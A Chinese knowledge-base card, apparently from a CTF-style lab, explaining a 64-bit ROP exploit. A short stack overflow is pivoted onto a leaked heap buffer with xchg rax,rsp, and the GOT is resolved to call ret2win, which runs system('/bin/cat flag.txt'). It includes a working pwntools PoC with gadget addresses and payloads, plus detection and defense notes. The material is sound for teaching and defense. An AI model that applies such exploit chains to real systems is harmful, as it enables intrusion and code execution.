---
id: binary-pwn-rop-x64-xchg-rax-rsp-heap-pivot-got-ret2win
title: 64 位短溢出 + 堆指针泄露：pop rax → xchg rax, rsp 把栈迁到堆，先调 foothold_function 解析 GOT 再用 pop rbp/add rax 偏移算出 ret2win 调 system("/bin/cat flag.txt")
type: scenario
domain: binary
path: binary/pwn/rop
technique: x64-xchg-rax-rsp-heap-pivot-got-offset-ret2win
tags:
- pwn
- rop
- amd64
- stack-pivot
- xchg
- heap
- got
- ret2win
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T13:40:22+08:00'
  notes: 已对照原文与全部截图（远程图 01-14、本地图 03/04）核对：checksec amd64/Partial RELRO/No canary/NX/No PIE 0x400000/RPATH '.'；pwnme 的 printf 堆指针+fgets(a1,256)+fgets(&s,64)；cyclic -l 0x6161616b→40；foothold_function GOT 0x602048、plt 0x400850、pop_rax 0x400b00、xchg_rax_rsp 0x400b02、mov_rax_raxaddr 0x400b05、add_rax_rbp 0x400b09、pop_rbp 0x400900、call_rax 0x40098e、offset=ret2win-foothold 与 payload/payload2 脚本均与图一致；ret2win 为 system('/bin/cat flag.txt')。已把共享库文件名改为 libxxx.so 占位（KB+staging 同步）。未验证点：未本地跑 PoC，未核对 flag 内容。原文无受影响版本声明，未设 versions；标题/别名/技术名/正文无竞赛或题目名、无 flag 格式前缀与来源信息。
url: /docs/binary/pwn/rop/binary-pwn-rop-x64-xchg-rax-rsp-heap-pivot-got-ret2win/
draft: false
kb_aliases:
- xchg rax rsp 栈迁移
- 64位 栈迁移 堆指针
- pivot 堆指针 栈迁移
- GOT 解析 偏移差 ret2win
- pop rax xchg rax rsp
- 短溢出迁堆 ROP
---

## 一句话结论

64 位程序栈溢出只能覆盖 saved rbp 与返回地址（0x28 字节到 saved RIP）、栈上放不下完整链时，若程序把一块可写堆缓冲的地址打印出来、并允许先用 `fgets(堆, 256)` 写入第一段数据，可用 `pop rax; ret` + `p64(堆指针)` + `xchg rax, rsp; ret` 把 RSP 换到堆上执行 ROP 链：链首先调 `foothold_function@plt` 强制解析 GOT，再 `mov rax,[rax]` 读出 GOT 里的真实地址，`pop rbp` 装入 `offset = ret2win - foothold_function`（两符号在同目录共享库内的偏移差），`add rax, rbp` 得到 `ret2win` 真实地址后 `call rax`，即执行 `ret2win()` 里的 `system("/bin/cat flag.txt")` 读 flag。

## 原理

- **题目结构（IDA 截图）**：`pwnme(char *a1)` 里 `char s; // [rsp+10h] [rbp-20h]`，`memset(&s, 0, 0x20uLL)`，`printf("The Old Gods kindly bestow upon you a place to pivot: %p\n", a1)` 打印堆指针，`fgets(a1, 256, stdin)` 先把第一段链写进堆，随后 `puts("Now kindly send your stack smash")` + `printf("> ")`，最后 `fgets(&s, 64, stdin)` 读第二段到 0x20 字节栈缓冲。
- **保护（checksec）**：amd64-64-little、Partial RELRO、No canary found、NX enabled、No PIE（0x400000），且 RPATH 为 `.`。No PIE 让 PLT/GOT 与程序内 gadget 地址固定。
- **溢出偏移**：gdb 在第二个 `fgets` 处下断/跑崩后 `cyclic -l 0x6161616b` → 40（0x28）= 0x20 缓冲 + 8 字节 saved rbp，即 saved RIP 在偏移 0x28。
- **为什么要迁堆**：第二次 `fgets(&s, 64)` 只给 0x28 之后 8 字节放返回地址，放不下完整 ROP；程序给了一块堆（`a1`）并把指针打印出来，等于“直接给出通往新世界的钥匙”。原文称 64 位下因截断符（0xa0）用不了 `leave; ret` gadget，改用两步：`pop rax; ret` 把 heap 装进 rax → `xchg rax, rsp; ret` 交换后 RSP=堆、原 RSP 进 rax，`ret` 从堆上取第一条地址开始执行。
- **ret2win 地址怎么算**：主程序里没有 system / `/bin/sh`；同目录共享库里有 `foothold_function()`（打印 foothold 提示）和 `__noreturn ret2win(void)`（`system("/bin/cat flag.txt"); exit(0);`）。`foothold_function@plt` 被主程序导入，且 Partial RELRO 下其 GOT 初始未解析（惰性绑定）：先在堆链开头调用一次 `foothold_function@plt`，动态链接器便把共享库中 foothold_function 的真实地址写进 `foothold_function@got`（0x602048）；随后 `pop rax; p64(got)` → `mov rax, [rax]` 取真实地址 → `pop rbp; p64(offset)`（offset = `ret2win - foothold_function`，同一共享库内偏移差在内存里同样成立）→ `add rax, rbp; ret` → `call rax` 调 ret2win。
- **链的排列**：堆链用 `fgets(a1, 256)` 写入（每项 qword 小端）；栈溢出段用 `'a'*(0x20+8) + pop_rax_ret + heap + xchg_rax_rsp`，返回时先 pop rax=heap，再交换栈指针进堆链。

## 触发条件

- x86-64 ELF，No PIE（或已泄露基址），NX enabled（只能 ROP 不能直接执行堆/栈）。
- 栈溢出可控字节不足以容纳完整链（本例第二次 fgets 长度 64，缓冲 0x20，saved RIP 偏移 0x28）。
- 程序把可控可写缓冲（堆）的地址打印出来，并允许在溢出前向该地址写入一段长数据（`fgets(a1, 256)`）。
- 主程序导入了目标库中某函数（GOT 可读）且库内存在可用的 ret2win 类函数；能算出同库两符号的偏移差。
- 能找到 `pop rax; ret`、`xchg rax, rsp; ret`（或等价 pivot）、`mov rax,[rax]; ret`、`pop rbp; ret`、`add rax, rbp; ret`、`call rax` 等 gadget（本题全部在 No PIE 主程序内）。

## 利用步骤

1. checksec + IDA：确认 amd64、No PIE、无 canary、NX；读 pwnme 看到打印堆指针、`fgets(a1,256)` 与 `fgets(&s,64)` 两次读。
2. gdb 在第二次 fgets 处爆破偏移：`cyclic -l 0x6161616b` → 40（0x28）。
3. IDA 打开同目录共享库：找到 `foothold_function` 与 `ret2win`（内部 `system("/bin/cat flag.txt"); exit(0);`），算 `offset = ret2win - foothold_function`（符号偏移差）。
4. 收堆指针：`recvuntil("...place to pivot: ")` 后 `heap = int(recv(14), 16)`。
5. 第一段（发往堆，`fgets(a1,256)` 最多 0x100 字节）：`p64(foothold_function_plt) + p64(pop_rax_ret) + p64(foothold_function_got) + p64(mov_rax_raxaddr_ret) + p64(pop_rbp_ret) + p64(offset) + p64(add_rax_rbp_ret) + p64(call_rax_ret)`；等第二个 `> ` 提示再发。
6. 第二段（栈溢出）：`'a'*0x28 + p64(pop_rax_ret) + p64(heap) + p64(xchg_rax_rsp)`；返回后 pop rax=heap → `xchg rax, rsp` → `ret` 进堆链。
7. 堆链执行：foothold_function 解析 GOT → 取 GOT 真址 → +offset → `call rax` 进 ret2win → 打印 flag 并 exit(0)。

## PoC

```python
from pwn import *
sh = process('./chall')              # 二进制名用占位
elf = ELF("./libxxx.so")              # 同目录共享库（库名用占位）
libc_foothold_function_plt = elf.symbols["foothold_function"]
libc_ret2win_plt = elf.symbols["ret2win"]

foothold_function_plt = 0x00400850
foothold_function_got = 0x00602048
pop_rax_ret          = 0x0000000000400b00
xchg_rax_rsp         = 0x0000000000400b02
mov_rax_raxaddr_ret  = 0x0000000000400b05
add_rax_rbp_ret      = 0x0000000000400b09
pop_rbp_ret          = 0x0000000000400900
call_rax_ret         = 0x000000000040098e
offset = libc_ret2win_plt - libc_foothold_function_plt

sh.recvuntil("The Old Gods kindly bestow upon you a place to pivot: ")
heap = int(sh.recv(14), 16)
sh.recvuntil("> ")

payload  = p64(foothold_function_plt)                 # 调用一次，让 GOT 被解析
payload += p64(pop_rax_ret) + p64(foothold_function_got)
payload += p64(mov_rax_raxaddr_ret)                   # rax = *(GOT) = foothold 真实地址
payload += p64(pop_rbp_ret) + p64(offset)             # rbp = ret2win - foothold 偏移差
payload += p64(add_rax_rbp_ret)                       # rax += rbp → ret2win 真实地址
payload += p64(call_rax_ret)                          # call ret2win
sh.sendline(payload)

sh.recvuntil("> ")

payload2  = 'a' * (0x20 + 0x08)                       # 0x20 缓冲 + 8 字节 saved rbp
payload2 += p64(pop_rax_ret) + p64(heap)              # rax = 堆指针
payload2 += p64(xchg_rax_rsp)                         # xchg rax, rsp → ret 进堆链
sh.sendline(payload2)

sh.recvuntil("into libxxx.so")
sh.interactive()
```

说明：gadget 地址与脚本行取自原文截图（No PIE 固定地址）；gadget 名沿用脚本变量名，具体指令以目标反汇编为准。原文运行后直接输出 flag 并退出。

## 变体与关联

- **同型（另一架构同类题）**：[[binary-pwn-rop-mips-pivot-got-libpivot-ret2win]]（MIPS 版用 `move $sp,$fp` gadget 迁到堆，GOT 读取/加法/调用全用 MIPS gadget）；本卡是 x86-64 版，用 `pop rax; xchg rax, rsp` 完成迁移，GOT 部分用 `pop_rax / mov rax,[rax] / pop rbp / add rax,rbp / call rax`。
- **xchg 两步迁移的另一场景**：[[binary-pwn-rop-two-stage-xchg-heap-stack-pivot]]（32 位间接调用点 ecx 持堆指针时 `xchg eax,ecx; call [eax]` 接 `xchg eax,esp`）；通用 `leave; ret` 迁 BSS 见 [[binary-pwn-stack-pivot-leave-ret-bss]]。
- **变体**：`xchg rax, rsp` 可换 `pop rsp; ret`、`leave; ret`（无截断约束时）或 `mov rsp, rax; ret` 等 pivot；程序不给堆指针时先泄堆地址或改迁 BSS 假栈；GOT 已解析/有 libc 泄漏时按常规 ret2libc 算 system。
- **边界**：`xchg rax, rsp` 后由 `ret` 进堆链，堆链首 qword 必须能直接作返回到的地址（PLT）；GOT 惰性绑定要求先调用一次目标函数；`fgets` 遇 0x0a 截断，payload 小端 qword 里不能出现换行字节（本题固定地址满足）。

## 检测与防御

- 检测：崩溃时 RSP 落在堆区（非 `[stack]` 映射）；执行流出现 `xchg rax, rsp`/`pop rsp` 等 pivot 指令序列后紧跟 `ret`；GOT 项首次调用后马上被 `mov rax,[rax]` 读出并与常量偏移相加 `call rax`。
- 防御：开启 PIE/ASLR 使 gadget 与堆地址不可预测；开启 Canary 拦截栈溢出；Full RELRO 让 GOT 只读；不要把可控缓冲区地址打印给用户；CET/shadow stack 等控制流完整性方案可阻断 ROP。
- 审计：关注“打印指针 + 两次读（大块读进堆/全局区、短读进小栈缓冲）”的输入模式以及不校验长度的 `fgets`/`read`。
